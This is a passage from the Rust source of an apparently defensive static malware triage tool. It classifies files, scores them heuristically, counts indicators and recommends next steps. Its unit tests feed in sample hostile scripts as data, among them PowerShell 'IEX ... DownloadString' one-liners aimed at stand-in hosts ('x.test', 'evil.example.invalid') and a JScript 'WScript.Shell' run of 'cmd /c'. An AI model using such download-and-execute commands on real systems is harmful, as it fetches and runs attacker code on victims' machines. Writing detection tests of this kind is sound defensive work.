//! One-screen triage: what the file is, how worried to be, the top reasons and which commands to run next.
//! Works on PE, Office, Java, Android, script and unknown files. Static only, nothing is executed.
use crate::script_scan::{Finding, ScriptReport};
use crate::{behavior, compiler, entropy, hashes, packers, pe_info, rules, strings, verdict};

fn sev_rank(s: &str) -> u8 { match s { "high" => 0, "warn" => 1, _ => 2 } }

fn from_report(kind: &str, r: &ScriptReport, bytes: &[u8], next: &[&str]) -> String {
    let mut o = header(kind, bytes);
    if !r.file_kind.is_empty() && r.file_kind != kind { o.push_str(&format!("detail    : {}\n", r.file_kind)); }
    let level = if r.score >= 60 { "HIGH" } else if r.score >= 30 { "SUSPICIOUS" } else if r.score > 0 { "LOW" } else { "CLEAN-LOOKING" };
    o.push_str(&format!("verdict   : {level} (heuristic score {}/100, capability not proof)\n", r.score));
    let mut f: Vec<&Finding> = r.findings.iter().filter(|x| !x.kind.starts_with("encoded layer")).collect();
    f.sort_by_key(|x| sev_rank(&x.severity));
    {
        let cnt = |sv: &str| r.findings.iter().filter(|x| !x.kind.starts_with("encoded layer") && x.severity == sv).count();
        let (h, w, i) = (cnt("high"), cnt("warn"), r.findings.iter().filter(|x| !x.kind.starts_with("encoded layer") && x.severity != "high" && x.severity != "warn").count());
        o.push_str(&format!("findings  : {h} high, {w} warn, {i} info{}\n", if r.layers > 0 { format!(" ({} encoded layer(s) decoded)", r.layers) } else { String::new() }));
    }
    o.push_str("top reasons:\n");
    if f.is_empty() { o.push_str("  none found\n"); }
    let mut seen = std::collections::HashSet::new(); let mut n = 0;
    for x in f { if n >= 15 { break; } if !seen.insert((x.kind.clone(), x.value.clone())) { continue; } n += 1; o.push_str(&format!("  [{}] {}: {}\n", x.severity, x.kind, x.value.chars().take(80).collect::<String>())); }
    next_steps(&mut o, next);
    o
}

fn header(kind: &str, bytes: &[u8]) -> String {
    format!("TRIAGE\nfile type : {kind}\nsize      : {} bytes\nmd5       : {}\nsha256    : {}\n", bytes.len(), hashes::hex(&hashes::md5(bytes)), hashes::hex(&hashes::sha256(bytes)))
}

fn next_steps(o: &mut String, next: &[&str]) {
    o.push_str("next steps:\n");
    for n in next { o.push_str(&format!("  don FILE {}\n", if *n == "(default report)" { "" } else { n })); }
    o.push_str("static analysis only: the file was never run.\n");
}

/// Recommended next actions derived from the verdict and the indicator mix
/// (build 103, after the risk-profile view of the audited repos).
fn recommended_actions(core: &str, net: usize, packed: bool) -> Vec<String> {
    let high = core.contains("verdict   : HIGH");
    let susp = core.contains("verdict   : SUSPICIOUS");
    let mut out: Vec<String> = vec![];
    if high {
        out.push("treat as hostile: do not run it; deeper analysis only in an isolated VM with networking off".into());
    }
    if net > 0 && (high || susp) {
        out.push("block or watch the listed URLs, domains and IPs at the perimeter".into());
    }
    if packed {
        out.push("it is packed or encrypted: unpack first - (don FILE unpack --emu) follows the stub in the interpreter and recovers what it decrypts, nothing runs on your machine; plain (don FILE unpack) handles the known packers".into());
        if high || susp {
            out.push("for the behaviour behind the stub, detonate it on your own CAPE server with (don FILE dynamic --server URL --yes): the sample runs in that server's guest VM, never here".into());
        }
    }
    if core.starts_with("Office") || core.contains("Office document") || core.contains("RTF document") {
        out.push("do not enable macros or editing; the extracted macro text is shown above".into());
    }
    out
}

/// One-screen triage text for any file. Adds an "indicators" line (URL/IP/domain/email/config counts) before the reasons.
/// "reflect.flag.ro" and "runtime.work" are Go package paths, not hosts: their
/// first label is a standard-library package name. Only consulted for Go/Rust
/// builds, and the number set aside is printed.
pub(crate) fn looks_like_package_path(domain: &str) -> bool {
    const PKG: &[&str] = &["errors", "reflect", "runtime", "syscall", "map", "sync", "time", "os", "io", "net", "http", "sort", "strconv", "strings", "fmt", "bytes", "context", "crypto", "encoding", "internal", "unicode", "hash", "math", "path", "regexp", "unsafe", "testing", "debug", "log", "bufio", "container", "embed", "flag", "index", "mime", "plugin", "vendor", "golang"];
    let first = domain.split('.').next().unwrap_or("");
    PKG.contains(&first)
}

pub fn triage(bytes: &[u8]) -> String {
    let t = triage_core(bytes);
    let io = crate::export::collect(bytes);
    let net = io.urls.len() + io.ips.len() + io.domains.len();
    let packed = t.contains("UPX")
        || t.contains("packed")
        || t.contains("Packer")
        || t.contains("not statically resolvable")
        || t.contains("custom-crypt");
    let rec = recommended_actions(&t, net, packed);
    let t = if rec.is_empty() { t } else {
        let block = format!("recommended:
{}", rec.iter().map(|r| format!("  - {r}
")).collect::<String>());
        match t.find("next steps:
") {
            Some(i) => format!("{}{}{}", &t[..i], block, &t[i..]),
            None => format!("{t}{block}"),
        }
    };
    // In a Go or Rust build, "reflect.flag.ro" is a package path, not a host: the
    // first label is a standard-library package name. Set those aside for the
    // count and say how many, so nothing disappears silently.
    let runtime_lang = t.contains("Go (golang)") || t.contains("Rust (rustc)");
    let pkg_like = if runtime_lang { io.domains.iter().filter(|d| looks_like_package_path(d)).count() } else { 0 };
    let host_domains = io.domains.len() - pkg_like;
    let parts: Vec<String> = [("URL", io.urls.len()), ("IP", io.ips.len()), ("domain", host_domains), ("email", io.emails.iter().filter(|e| !e.split('@').next().unwrap_or("").contains('-') && !e.ends_with("@openssh.com") && !e.ends_with("@libssh.org") && !e.ends_with("@ssh.com")).count()), ("crypto address", io.crypto.len()), ("config value", io.config.len())]
        .into_iter().filter(|(_, n)| *n > 0).map(|(l, n)| format!("{n} {l}{}", if n == 1 { "" } else { "s" })).collect();
    if parts.is_empty() { return t; }
    let line = if pkg_like > 0 {
        format!("indicators: {} (see: ioc; {pkg_like} more host-like string(s) match Go/Rust package names and are not counted)\n", parts.join(", "))
    } else {
        format!("indicators: {} (see: ioc)\n", parts.join(", "))
    };
    match t.find("top reasons:\n") {
        Some(i) => format!("{}{}{}", &t[..i], line, &t[i..]),
        None => t,
    }
}

/// Triage plus the name-vs-content check (extension mismatch flagging).
pub fn triage_named(bytes: &[u8], file_name: &str) -> String {
    let t = triage(bytes);
    let mut extra = String::new();
    if let Some(n) = crate::filetype::mismatch_note(file_name, bytes) {
        extra.push_str(&format!("name check: {n}\n"));
    }
    let tt = crate::filetype::true_type(bytes);
    extra.push_str(&format!("true type : {tt} (from content, not the name)\n"));
    match t.find("file type : ") {
        Some(i) => {
            let eol = t[i..].find('\n').map(|x| i + x + 1).unwrap_or(t.len());
            format!("{}{}{}", &t[..eol], extra, &t[eol..])
        }
        None => format!("{extra}{t}"),
    }
}

fn asar_triage(bytes: &[u8]) -> String {
    let mut o = header("Electron asar archive", bytes);
    match crate::asar::parse(bytes) {
        Some((entries, _)) => {
            let js = entries.iter().filter(|e| e.path.ends_with(".js")).count();
            let bins = entries.iter().filter(|e| e.executable || e.path.ends_with(".node") || e.path.ends_with(".dll") || e.path.ends_with(".exe")).count();
            o.push_str(&format!("verdict   : {} files ({} JavaScript, {} native/executable)\n", entries.len(), js, bins));
            for e in entries.iter().take(15) {
                o.push_str(&format!("  {:>9}  {}{}\n", e.size, e.path, if e.unpacked { " (unpacked)" } else { "" }));
            }
            if entries.len() > 15 { o.push_str(&format!("  ... and {} more\n", entries.len() - 15)); }
        }
        None => o.push_str("verdict   : asar-looking header but the archive could not be parsed\n"),
    }
    next_steps(&mut o, &["asar (list)", "asar --extract DIR", "case --out DIR"]);
    o
}

fn triage_core(bytes: &[u8]) -> String {
    if crate::ext_scan::is_extension(bytes) { return from_report("browser extension", &crate::ext_scan::scan_ext(bytes), bytes, &["(default report)", "case --out DIR", "ioc"]); }
    if crate::asar::is_asar(bytes) { return asar_triage(bytes); }
    if crate::apk_scan::is_apk(bytes) || crate::apk_scan::is_dex(bytes) { return from_report("Android APK/DEX", &crate::apk_scan::scan(bytes), bytes, &["(default report)", "case --out DIR", "ioc"]); }
    if crate::office_scan::is_office(bytes) { return from_report(if bytes.starts_with(b"{\\rtf") { "RTF document" } else { "Office document" }, &crate::office_scan::scan(bytes), bytes, &["(default report)", "case --out DIR", "ioc"]); }
    if crate::java_scan::is_java(bytes) {
        let r = crate::java_scan::scan(bytes);
        let sr = ScriptReport { file_kind: r.file_kind.clone(), layers: 0, score: r.score, findings: r.findings.clone() };
        return from_report("Java class/jar", &sr, bytes, &["decompile", "case --out DIR", "ioc"]);
    }
    if crate::python_scan::is_python(bytes) && pe_info::parse(bytes.to_vec()).is_err() {
        let mut o = header("Python bytecode / PyInstaller", bytes);
        o.push_str("verdict   : see the finding list below (capability, not proof)\n");
        for l in crate::python_scan::report(bytes, false).lines().filter(|l| l.starts_with("[finding]")).take(6) { o.push_str(&format!("  {l}\n")); }
        next_steps(&mut o, &["py", "py --raw", "case --out DIR"]);
        return o;
    }
    if let Some(t) = archive_triage(bytes) { return t; }
    if bytes.starts_with(b"%PDF-") { return pdf_triage(bytes); }
    if bytes.starts_with(b"\x7fELF") { return elf_triage(bytes); }
    if is_macho(bytes) { return macho_triage(bytes); }
    if let Some(t) = image_triage(bytes) { return t; }
    if is_iso(bytes) { return iso_triage(bytes); }
    if is_lnk(bytes) { return lnk_triage(bytes); }
    if is_onenote(bytes) { return onenote_triage(bytes); }
    if bytes.starts_with(b"PK\x03\x04") {
        if let Some(t) = zip_triage(bytes) { return t; }
    }
    if crate::script_scan::looks_like_script(bytes) && pe_info::parse(bytes.to_vec()).is_err() {
        let mut r = crate::script_scan::scan(bytes);
        let low = String::from_utf8_lossy(bytes).to_lowercase();
        let is_iqy = { let t = low.trim_start(); t.starts_with("web\r\n") || t.starts_with("web\n") } && low.contains("http");
        let is_url = low.trim_start().starts_with("[internetshortcut]");
        let kind = if is_url { "Internet shortcut (.url)" } else if low.trim_start().starts_with("windows registry editor") || low.trim_start().starts_with("regedit4") { "Registry file (.reg)" } else if low.contains("<hta:application") { "HTA application" } else if low.contains("<scriptlet") { "Windows scriptlet (.sct)" } else if low.trim_start().starts_with("<job") || low.trim_start().starts_with("<package") { "Windows Script File (.wsf)" } else if is_iqy { "Excel web query (.iqy)" } else if low.trim_start().starts_with("@echo off") { "batch file" } else if low.contains("<html") { "HTML page" } else { "script / text" };
        if kind == "Registry file (.reg)" { for f in reg_checks(&low) { r.score = (r.score + if f.severity == "high" { 40 } else { 15 }).min(100); r.findings.push(f); } }
        if is_iqy { r.score = (r.score + 40).min(100); r.findings.push(crate::script_scan::Finding { kind: "remote web query".into(), severity: "high".into(), layer: 0, value: "Excel will fetch data from a remote URL when opened".into(), note: "a known way to pull a payload into Excel".into() }); }
        if is_url { for f in url_shortcut(&low) { r.score = (r.score + if f.severity == "high" { 40 } else { 15 }).min(100); r.findings.push(f); } }
        if let Some(f) = html_smuggling(&low) { r.score = (r.score + 45).min(100); r.findings.push(f); }
        return from_report(kind, &r, bytes, &["deobf", "case --out DIR", "ioc"]);
    }
    let Ok(p) = pe_info::parse(bytes.to_vec()) else {
        let mut o = header("unknown (not PE, Office, Java, APK, script)", bytes);
        let mut cnt = [0usize; 256]; for &b in bytes { cnt[b as usize] += 1; }
        let ent = if bytes.is_empty() { 0.0 } else { cnt.iter().filter(|&&c| c > 0).map(|&c| { let p = c as f64 / bytes.len() as f64; -p * p.log2() }).sum::<f64>() };
        let pay = if bytes.len() <= (48 << 20) { crate::carve::carve(bytes) } else { Vec::new() };
        let pes: Vec<_> = pay.iter().filter(|p| p.kind == "PE image").collect();
        let mut score = 0u32; let mut why: Vec<String> = Vec::new();
        if !pes.is_empty() { score += 55; why.push(format!("  [high] {} embedded Windows program(s) found, first at offset {} ({} bytes, {})", pes.len(), pes[0].offset, pes[0].size, pes[0].encoding)); }
        if pay.iter().any(|p| p.encoding.starts_with("xor")) { score += 20; why.push("  [high] an embedded payload is single-byte XOR encoded".into()); }
        let others = pay.len() - pes.len();
        if others > 0 { why.push(format!("  [info] {others} other embedded file header(s) (archives, documents)")); }
        if ent > 7.5 && bytes.len() > 4096 { why.push(format!("  [info] very high entropy {ent:.2}/8: compressed or encrypted data")); }
        let score = score.min(100);
        o.push_str(&format!("entropy   : {ent:.2} / 8\n"));
        if score > 0 { o.push_str(&format!("verdict   : {} (heuristic score {score}/100, capability not proof)\n", if score >= 60 { "HIGH" } else { "SUSPICIOUS" })); }
        else { o.push_str("verdict   : cannot judge from structure\n"); }
        o.push_str("top reasons:\n");
        if why.is_empty() { o.push_str("  none found\n"); }
        for w in why.iter().take(6) { o.push_str(w); o.push('\n'); }
        next_steps(&mut o, &["strings", "carve", "entropy", "ioc", "rules", "yara-export"]);
        return o;
    };
    let s = strings::extract(&p.bytes, 5);
    let strs: Vec<String> = s.iter().map(|f| f.text.clone()).collect();
    let (v, bs) = verdict::analyze_with_behaviours(&p);
    let pk = packers::detect(&p);
    let dets = compiler::detect(&p, &s);
    let m = rules::match_default(&p.bytes, Some(&p));
    let (w, label) = rules::verdict(&m);
    let kind = if p.clr.is_some() { ".NET assembly" } else { "Windows PE" };
    let mut o = header(&format!("{kind} ({})", p.headers.machine), bytes);
    let runtime_lang = dets.first().map(|d| d.toolchain.contains("Go") || d.toolchain.contains("Rust")).unwrap_or(false);
    o.push_str(&format!("compiler  : {}\n", dets.first().map(|d| format!("{} [{} confidence]", d.toolchain, d.confidence)).unwrap_or_else(|| "unknown".into())));
    o.push_str(&format!("structure : {} (score {})\n", v.level, v.score));
    if v.opaque {
        o.push_str("payload   : ENCRYPTED or custom-crypted - NOT statically resolvable. The code behind the stub is ciphertext, so an empty strings/imports list here is expected and means nothing about safety. Direct syscalls and user-mode injection into a real system process are beyond this emulator, so the honest verdict is: encrypted, statically opaque, needs a sandbox or kernel-level tracing.\n");
    }
    {
        let hot = entropy::hot_regions(&p);
        if let Some((name, size, ent, share)) = hot.first() {
            let tail = if pk.is_empty() {
                "no named packer matches it, so nothing here has recovered the payload: it is present and still encrypted"
            } else {
                "the named packer unpacks it at runtime, so the static report cannot show what it becomes"
            };
            o.push_str(&format!("region    : '{name}' holds {size} bytes at entropy {ent:.2} ({share:.0}% of the file) - compressed or encrypted payload; {tail}. (don FILE unpack --emu) follows the stub in the interpreter to try to get it out\n"));
            for (n, sz, e, sh) in hot.iter().skip(1).take(2) {
                o.push_str(&format!("            '{n}' holds {sz} bytes at entropy {e:.2} ({sh:.0}% of the file)\n"));
            }
        }
    }
    o.push_str(&format!("rules     : {label} ({w}/100)\n"));
    // The yara-x engine over the bundled rule files, on its own line and named
    // as its own engine: it answers a different question from the line above.
    let yr = crate::report::scan_bundled(&p.bytes);
    match (&yr.failed, yr.matches.len()) {
        (Some(f), _) => o.push_str(&format!("yara-x    : did not run - {f}\n")),
        (None, 0) => o.push_str(&format!("yara-x    : no match from {} bundled rule(s) ({})\n", yr.rules, yr.origin)),
        (None, n) => {
            let names: Vec<&str> = yr.matches.iter().map(|m| m.name.as_str()).take(4).collect();
            let more = if n > names.len() { format!(" (+{} more)", n - names.len()) } else { String::new() };
            o.push_str(&format!("yara-x    : {n} of {} bundled rule(s) matched: {}{more}\n", yr.rules, names.join(", ")));
        }
    }
    if !yr.errors.is_empty() {
        o.push_str(&format!("            {} rule file(s) did not compile, so they were not evaluated: {}\n", yr.errors.len(), yr.errors.join("; ")));
    }
    o.push_str(&format!("signature : {}\n", if p.certs.is_empty() { "unsigned" } else { "has a certificate table (not verified)" }));
    {
        let ts = p.headers.timestamp;
        let now = crate::wallclock::unix_now();
        let note = if ts == 0 { "zero (stripped or reproducible build)" } else if (ts as u64) > now + 86400 { if p.clr.is_some() { "in the future: normal for deterministic .NET builds (the field is a hash, not a date)" } else { "in the future (forged or wrong)" } } else if ts < 946684800 { "before 2000 (likely forged)" } else { "plausible (can still be forged)" };
        o.push_str(&format!("built     : {} - {}\n", p.headers.timestamp_utc, note));
        let ep = p.headers.entry_rva;
        let sec = p.sections.iter().find(|x| ep >= x.virtual_address && ep < x.virtual_address.saturating_add(x.virtual_size.max(x.raw_size)));
        let common = [".text", "text", ".code", "code", ".init", "CODE", ".itext"];
        let mut e = match sec { Some(x) => format!("entry     : {ep:#x} in section '{}'", x.name), None => format!("entry     : {ep:#x} outside every section (suspicious)") };
        if let Some(x) = sec { if !common.contains(&x.name.as_str()) { e.push_str(" (not a usual code section)"); } if x.writable { e.push_str(" (writable)"); } }
        o.push_str(&e); o.push('\n');
        let odd: Vec<&str> = p.sections.iter().map(|x| x.name.as_str()).filter(|n| n.is_empty() || n.chars().any(|c| !c.is_ascii_graphic()) ).collect();
        if !odd.is_empty() { o.push_str(&format!("sections  : {} section(s) with empty or unprintable names\n", odd.len())); }
    }
    match &p.version_info {
        None => o.push_str("version   : no version resource (common for malware and tiny tools)\n"),
        Some(vi) => {
            let get = |k: &str| vi.strings.iter().find(|(n, _)| n.eq_ignore_ascii_case(k)).map(|(_, v)| v.trim().to_string()).filter(|v| !v.is_empty());
            let parts: Vec<String> = [("company", get("CompanyName")), ("product", get("ProductName")), ("original name", get("OriginalFilename"))].into_iter().filter_map(|(l, v)| v.map(|v| format!("{l}: {}", v.chars().take(40).collect::<String>()))).collect();
            let mut line = if parts.is_empty() { "version   : resource present but no company/product/original name".to_string() } else { format!("version   : {}", parts.join(" | ")) };
            if let (Some(fx), Some(st)) = (&vi.fixed_file_version, &vi.file_version) {
                if version_differs(fx, st) { line.push_str(&format!(" | FileVersion text '{st}' differs from the binary value {fx}")); }
            }
            o.push_str(&line); o.push('\n');
        }
    }
    let nimp = p.imports.len() + p.delay_imports.len();
    o.push_str(&format!("imports   : {nimp} functions, {} exports, TLS callbacks: {}\n", p.exports.len(), if p.tls.is_some() { "yes" } else { "no" }));
    if let Some(ov) = &p.overlay { o.push_str(&format!("overlay   : {} bytes at {:#x}, entropy {:.2}, embedded signatures: {}\n", ov.size, ov.offset, ov.entropy, ov.embedded.len())); }
    let hits = crate::apis::scan(&p.imports, &p.delay_imports);
    if !hits.is_empty() {
        let mut cats: Vec<&str> = hits.iter().map(|h| h.category).collect(); cats.sort(); cats.dedup();
        let more = cats.len().saturating_sub(4);
        let shown = cats.iter().take(4).cloned().collect::<Vec<_>>().join(", ");
        // In a Go or Rust binary these imports belong to the language runtime, so
        // calling them "risky" claims intent the file does not have.
        let note = if runtime_lang { " - these are the language runtime's imports, not code written for this task" } else { "" };
        o.push_str(&format!("api groups: {}{} ({} import(s) in those groups{note})\n", shown, if more > 0 { format!(" +{more} more") } else { String::new() }, hits.len()));
    }
    let carved = crate::carve::carve(&p.bytes).into_iter().filter(|c| c.offset > 0).count();
    if carved > 0 { o.push_str(&format!("embedded  : {carved} possible embedded file(s), see: carve\n")); }
    let (rq, rwhy) = crate::ransom::quick_signals(&strs);
    if rq > 0 {
        o.push_str(&format!("ransom    : {rq} locker signal(s) - {} (see: ransom)\n", rwhy.first().cloned().unwrap_or_default()));
    }
    o.push_str("top reasons:\n");
    let mut n = 0;
    for r in v.reasons.iter().take(2) { o.push_str(&format!("  [structure] {r}\n")); n += 1; }
    for h in pk.iter().filter(|h| h.kind != "heuristic").take(2) { o.push_str(&format!("  [packer] {} ({} confidence)\n", h.name, h.confidence)); n += 1; }
    let mut bsr: Vec<_> = bs.iter().collect(); bsr.sort_by_key(|b| match b.confidence { "high" => 0, "medium" => 1, _ => 2 });
    for b in bsr.iter().take(4) {
        // cpuid and rdtsc in a Go or Rust binary are the runtime's, so the reason
        // line says that instead of leaving it to read as a check on the analyst
        let runtime = runtime_lang && (b.name.starts_with("CPUID feature detection") || b.name == "timing checks");
        o.push_str(&format!("  [behavior/{}] {}{}\n", b.confidence, b.name, if runtime { " - language runtime, not intent" } else { "" }));
        n += 1;
    }
    for r in m.iter().take(3) { o.push_str(&format!("  [rule/{}] {}\n", r.severity, r.rule)); n += 1; }
    if n == 0 { o.push_str("  none found\n"); }
    let mut nx = vec!["behavior", "packers", "mitre", "net", "case --out DIR"];
    if p.clr.is_some() { nx.insert(0, "il"); }
    if rq > 0 { nx.insert(0, "ransom"); }
    next_steps(&mut o, &nx);
    o
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn hot_region_is_named_and_points_at_the_unpacker() {
        let mut b = std::fs::read(concat!(env!("CARGO_MANIFEST_DIR"), "/tests/fixtures/mpress-real.exe")).unwrap();
        let mut i = 0;
        while i + 8 <= b.len() {
            if &b[i..i + 8] == b".MPRESS1" {
                b[i..i + 8].copy_from_slice(b".rdata\0\0");
            }
            i += 1;
        }
        let t = triage_core(&b);
        assert!(t.contains("region"), "{t}");
        assert!(t.contains("'.rdata'"), "{t}");
        assert!(t.contains("% of the file"), "{t}");
        assert!(t.contains("unpack --emu"), "{t}");
    }

    #[test]
    fn triage_kinds() {
        let apk = std::fs::read(concat!(env!("CARGO_MANIFEST_DIR"), "/tests/fixtures/android-sample.apk")).unwrap();
        let t = triage(&apk);
        assert!(t.contains("Android") && t.contains("HIGH"), "{t}");
        let t = triage(b"just some plain bytes \x00\x01\x02");
        assert!(t.contains("TRIAGE"));
        let t = triage(b"powershell -nop -w hidden IEX (New-Object Net.WebClient).DownloadString('http://x.test/a')");
        assert!(t.contains("script"), "{t}");
    }
}

/// Triage every regular file directly inside a folder (no recursion, files over 64 MB skipped) and print one table row per file.
/// Static only: files are read as bytes and never run.
pub fn batch(dir: &std::path::Path) -> String { batch_min(dir, 0) }

pub fn batch_min(dir: &std::path::Path, min_score: u32) -> String {
    let mut rows: Vec<(u32, String)> = Vec::new();
    let mut names: Vec<std::path::PathBuf> = match list_files(dir) {
        Ok(v) => v,
        Err(e) => return format!("cannot read folder {}: {e}\n", dir.display()),
    };
    names.sort();
    for p in &names {
        let name = rel_name(dir, p);
        let md = std::fs::metadata(p).map(|m| m.len()).unwrap_or(0);
        if md > 64 * 1024 * 1024 { rows.push((0, format!("{:<34} {:<34} skipped (over 64 MB)", cut(&name, 34), "-"))); continue; }
        let b = match std::fs::read(p) { Ok(b) => b, Err(e) => { rows.push((0, format!("{:<34} unreadable: {e}", cut(&name, 34)))); continue; } };
        let t = triage(&b);
        let get = |k: &str| t.lines().find(|l| l.starts_with(k)).and_then(|l| l.split_once(':')).map(|(_, v)| v.trim().to_string()).unwrap_or_default();
        let kind = get("file type");
        let verdict = { let v = get("verdict"); if !v.is_empty() { v } else { format!("rules {}", get("rules")) } };
        let verdict = verdict.replace(", capability not proof)", ")").replace("see the finding list below (capability, not proof)", "see findings: run py");
        let rank = verdict.split(|c: char| !c.is_ascii_digit()).filter_map(|x| x.parse::<u32>().ok()).next().unwrap_or(0);
        rows.push((rank, format!("{:<34} {:<34} {}", cut(&name, 34), cut(&kind, 34), verdict)));
    }
    rows.sort_by(|a, b| b.0.cmp(&a.0));
    let total = rows.len();
    if min_score > 0 { rows.retain(|(r, _)| *r >= min_score); }
    let mut o = if min_score > 0 {
        format!("BATCH TRIAGE of {} ({} files, highest score first) - showing {} with score >= {}\n", dir.display(), total, rows.len(), min_score)
    } else {
        format!("BATCH TRIAGE of {} ({} files, highest score first)\n", dir.display(), total)
    };
    o.push_str(&format!("{:<34} {:<34} {}\n", "file", "type", "verdict"));
    for (_, r) in rows { o.push_str(&r); o.push('\n'); }
    o.push_str("static analysis only: no file was run.\n");
    o
}

fn cut(s: &str, n: usize) -> String { if s.chars().count() <= n { s.to_string() } else { format!("{}~", s.chars().take(n - 1).collect::<String>()) } }

#[cfg(test)]
mod batch_tests {
    #[test]
    fn batch_lists_files_and_skips_dirs() {
        let d = std::env::temp_dir().join(format!("don_batch_{}", std::process::id()));
        std::fs::create_dir_all(d.join("sub")).unwrap();
        std::fs::write(d.join("a.js"), b"var x = eval(unescape('%61'));").unwrap();
        std::fs::write(d.join("b.bin"), vec![0u8; 64]).unwrap();
        let out = super::batch(&d);
        let _ = std::fs::remove_dir_all(&d);
        assert!(out.contains("2 files"), "{out}");
        assert!(out.contains("a.js") && out.contains("b.bin") && !out.contains("sub"), "{out}");
    }
}

/// Recovered source text for file types that have one: Java (decompile), Python (py), .NET (il).
/// Returns (window title, text). Static only. None when the type has no recovered source.
pub fn source_text(bytes: &[u8]) -> Option<(&'static str, String)> {
    if crate::java_scan::is_java(bytes) { return Some(("Recovered source: Java", crate::java_dis::render(bytes, false))); }
    if crate::python_scan::is_python(bytes) && pe_info::parse(bytes.to_vec()).is_err() { return Some(("Recovered source: Python", crate::python_scan::report(bytes, false))); }
    if let Ok(p) = pe_info::parse(bytes.to_vec()) { if p.clr.is_some() { return Some(("Recovered code: .NET IL", crate::dotnet_il::render(&p, false))); } }
    None
}

/// Keep only the lines containing `q` (case-insensitive) and say how many matched. Empty query returns the text unchanged.
pub fn filter_lines(txt: &str, q: &str) -> String {
    let q = q.trim().to_lowercase();
    if q.is_empty() { return txt.to_string(); }
    let v: Vec<&str> = txt.lines().filter(|l| l.to_lowercase().contains(&q)).collect();
    format!("{} matching line(s)\n{}", v.len(), v.join("\n"))
}

#[cfg(test)]
mod filter_tests {
    #[test]
    fn filters_case_insensitively() {
        let t = "alpha\nBeta one\nbeta two\ngamma";
        assert_eq!(super::filter_lines(t, " BETA "), "2 matching line(s)\nBeta one\nbeta two");
        assert_eq!(super::filter_lines(t, ""), t);
        assert!(super::filter_lines(t, "zzz").starts_with("0 matching"));
    }
}

#[cfg(test)]
mod pe_line_tests {
    #[test]
    fn pe_triage_has_built_and_entry_lines() {
        let b = std::fs::read(concat!(env!("CARGO_MANIFEST_DIR"), "/tests/fixtures/t64-upx.exe")).unwrap();
        let t = super::triage(&b);
        assert!(t.contains("\nbuilt     : "), "{t}");
        assert!(t.contains("\nentry     : ") && t.contains("UPX1"), "{t}");
    }
}

/// True when the FileVersion text and the binary fixed version name different numbers (first dotted number compared, trailing ".0" ignored).
fn version_differs(fixed: &str, text: &str) -> bool {
    let norm = |x: &str| -> String {
        let y = x.replace(',', ".").replace(' ', "");
        let Some(st0) = y.find(|c: char| c.is_ascii_digit()) else { return String::new() };
        let mut n: String = y[st0..].chars().take_while(|c| c.is_ascii_digit() || *c == '.').collect();
        while n.ends_with(".0") { n.truncate(n.len() - 2); }
        n.trim_end_matches('.').to_string()
    };
    !norm(text).is_empty() && norm(fixed) != norm(text)
}

#[cfg(test)]
mod version_tests {
    use super::version_differs as d;
    #[test]
    fn version_compare() {
        assert!(!d("2.2.14.0", "2.2.14"));
        assert!(!d("0.76.0.0", "Release 0.76 (with embedded help)"));
        assert!(!d("1,0,0,1", "1.0.0.1"));
        assert!(d("1.0.0.0", "9.9.9"));
        assert!(!d("1.0.0.0", "none"));
    }
}

#[cfg(test)]
mod findings_line_tests {
    #[test]
    fn script_triage_has_findings_line() {
        let t = super::triage(b"var x = eval(unescape('%61%6c%65%72%74'));\nvar y = new ActiveXObject('WScript.Shell');\ny.Run('cmd /c calc');");
        assert!(t.contains("\nfindings  : "), "{t}");
    }
}

#[cfg(test)]
mod indicator_tests {
    #[test]
    fn indicators_line_counts_urls() {
        let t = super::triage(b"$u='http://evil.example.invalid/a.exe'; iex (New-Object Net.WebClient).DownloadString($u)");
        assert!(t.contains("\nindicators: ") && t.contains(" URL"), "{t}");
        let before = t.find("indicators:").unwrap();
        assert!(before < t.find("top reasons:").unwrap(), "{t}");
    }
}

/// Triage for a plain ZIP archive (not Office, Java or APK): entry count, risky entry types, double extensions, encryption.
/// Entries are only listed and counted, never extracted to disk or run.
fn zip_triage(bytes: &[u8]) -> Option<String> {
    let es = crate::java_scan::read_zip(bytes)?;
    let mut o = header("ZIP archive", bytes);
    let risky = ["exe", "dll", "scr", "com", "js", "jse", "vbs", "vbe", "wsf", "hta", "ps1", "bat", "cmd", "lnk", "jar", "msi", "iso", "img", "cpl", "reg"];
    let docs = ["pdf", "doc", "docx", "xls", "xlsx", "ppt", "txt", "jpg", "jpeg", "png", "rtf", "zip"];
    let ext = |n: &str| n.rsplit('.').next().map(|e| e.to_ascii_lowercase()).unwrap_or_default();
    let total: usize = es.iter().map(|e| e.data.len()).sum();
    let enc = es.iter().filter(|e| e.encrypted).count();
    let rk: Vec<&crate::java_scan::Entry> = es.iter().filter(|e| !e.name.ends_with('/') && risky.contains(&ext(&e.name).as_str())).collect();
    let dbl: Vec<&crate::java_scan::Entry> = es.iter().filter(|e| { let n = e.name.rsplit('/').next().unwrap_or(""); let parts: Vec<&str> = n.split('.').collect(); parts.len() >= 3 && docs.contains(&parts[parts.len() - 2].to_ascii_lowercase().as_str()) && risky.contains(&ext(n).as_str()) }).collect();
    let nested = es.iter().filter(|e| matches!(ext(&e.name).as_str(), "zip" | "rar" | "7z" | "gz" | "iso")).count();
    let mut score = 0u32;
    o.push_str(&format!("entries   : {} files, {} unpacked, {} encrypted\n", es.len(), if total >= 1024 { format!("about {} KB", total / 1024) } else { format!("{total} bytes") }, enc));
    if enc > 0 { score += 15; }
    if !rk.is_empty() { score += 20; }
    if !dbl.is_empty() { score += 40; }
    let level = if score >= 50 { "HIGH" } else if score >= 20 { "SUSPICIOUS" } else if score > 0 { "LOW" } else { "CLEAN-LOOKING" };
    o.push_str(&format!("verdict   : {level} (heuristic score {score}/100, capability not proof)\n"));
    o.push_str("top reasons:\n");
    let mut n = 0;
    for e in dbl.iter().take(3) { o.push_str(&format!("  [high] double extension: {}\n", e.name.chars().take(70).collect::<String>())); n += 1; }
    if !rk.is_empty() { o.push_str(&format!("  [warn] {} runnable or script file(s), e.g. {}\n", rk.len(), rk[0].name.chars().take(60).collect::<String>())); n += 1; }
    if enc > 0 { o.push_str(&format!("  [warn] {enc} password-protected entr{} (contents cannot be scanned)\n", if enc == 1 { "y" } else { "ies" })); n += 1; }
    if nested > 0 { o.push_str(&format!("  [warn] {nested} nested archive(s)\n")); n += 1; }
    if n == 0 { o.push_str("  none found\n"); }
    next_steps(&mut o, &["strings", "carve", "ioc", "rules", "yara-export"]);
    Some(o)
}

#[cfg(test)]
mod zip_triage_tests {
    fn stored_zip(names: &[&str]) -> Vec<u8> {
        let mut out = Vec::new(); let mut cd = Vec::new();
        for n in names {
            let off = out.len() as u32;
